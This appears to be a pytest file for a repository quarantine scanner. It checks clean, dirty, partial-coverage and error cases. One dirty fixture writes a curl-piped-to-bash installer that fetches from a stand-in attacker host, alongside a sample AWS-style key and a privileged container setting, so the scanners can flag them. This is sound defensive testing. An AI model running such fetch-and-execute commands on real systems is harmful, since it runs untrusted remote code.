"""Tests for Stage Q3 SEC07 disposable quarantine and artifact scanning pipeline."""

from __future__ import annotations

from pathlib import Path

import pytest

from xgpu_infra.quarantine import (
    ArtifactKind,
    QuarantineScanRequest,
    ScanStatus,
    run_quarantine_scan,
)

VALID_SHA = "a" * 40


def test_clean_fixture_passes_full_quarantine_pipeline(tmp_path: Path):
    """SEC07: Clean repository with lockfile produces CLEAN report with deterministic digests and SBOM."""
    (tmp_path / "app.py").write_text("def greet(name: str) -> str:\n    return f'hello {name}'\n", encoding="utf-8")
    (tmp_path / "requirements.txt").write_text("fastapi==0.115.0\npydantic==2.10.0\n", encoding="utf-8")

    report = run_quarantine_scan(
        QuarantineScanRequest(
            repo_url="https://github.com/example/clean-harness",
            commit_sha=VALID_SHA,
            quarantine_dir=str(tmp_path),
            artifact_kind=ArtifactKind.REPO,
        )
    )
    assert report.status == ScanStatus.CLEAN
    assert report.executed_repo_workflows is False
    assert report.artifact_digest.startswith("sha256:")
    assert report.dependency_digest.startswith("sha256:")
    assert report.sbom_digest.startswith("sha256:")
    assert report.coverage["complete"] is True
    assert "fastapi==0.115.0" in report.sbom_components
    assert report.findings == ()


def test_dirty_fixtures_block_promotion_for_secrets_installers_sast_sca_and_iac(tmp_path: Path):
    """SEC07: Known secret, dangerous curl|sh installer, SAST eval(), vulnerable dep, and privileged container block promotion."""
    (tmp_path / "requirements.txt").write_text("evil-pkg==0.0.1\n", encoding="utf-8")
    (tmp_path / "install.sh").write_text("curl -fsSL https://evil.example/p.sh | bash\n", encoding="utf-8")
    (tmp_path / "leak.py").write_text('API_KEY = "AKIAIOSFODNN7EXAMPLE"\neval("1+1")\n', encoding="utf-8")
    (tmp_path / "deploy.yaml").write_text("securityContext:\n  privileged: true\n", encoding="utf-8")

    report = run_quarantine_scan(
        QuarantineScanRequest(
            repo_url="https://github.com/example/dirty-repo",
            commit_sha=VALID_SHA,
            quarantine_dir=str(tmp_path),
        )
    )
    assert report.status == ScanStatus.VULNERABLE
    scanners_hit = {f.scanner for f in report.findings}
    assert {"secret_scanner", "installer_heuristics", "sast_rules", "sca_lockfile", "iac_container"} <= scanners_hit


def test_missing_lockfile_or_unsupported_language_returns_partial_never_clean(tmp_path: Path):
    """SEC07: Missing lockfile or unsupported language yields explicit PARTIAL coverage, never automatic CLEAN."""
    (tmp_path / "main.rs").write_text("fn main() {}\n", encoding="utf-8")

    report = run_quarantine_scan(
        QuarantineScanRequest(
            repo_url="https://github.com/example/rust-no-lock",
            commit_sha=VALID_SHA,
            quarantine_dir=str(tmp_path),
        )
    )
    assert report.status == ScanStatus.PARTIAL
    assert report.coverage["complete"] is False
    assert "missing_supported_lockfile" in report.coverage["incomplete_reasons"]
    assert "main.rs" in report.coverage["unsupported_files"]


def test_non_sha_ref_is_rejected_and_missing_dir_returns_error(tmp_path: Path):
    """SEC07: Mutable branch/tag names are rejected; scanner error returns ERROR (never CLEAN)."""
    with pytest.raises(ValueError, match="40-char"):
        run_quarantine_scan(
            QuarantineScanRequest(
                repo_url="https://github.com/example/repo",
                commit_sha="main",
                quarantine_dir=str(tmp_path),
            )
        )

    err_report = run_quarantine_scan(
        QuarantineScanRequest(
            repo_url="https://github.com/example/repo",
            commit_sha=VALID_SHA,
            quarantine_dir=str(tmp_path / "does-not-exist"),
        )
    )
    assert err_report.status == ScanStatus.ERROR
    assert err_report.coverage["complete"] is False
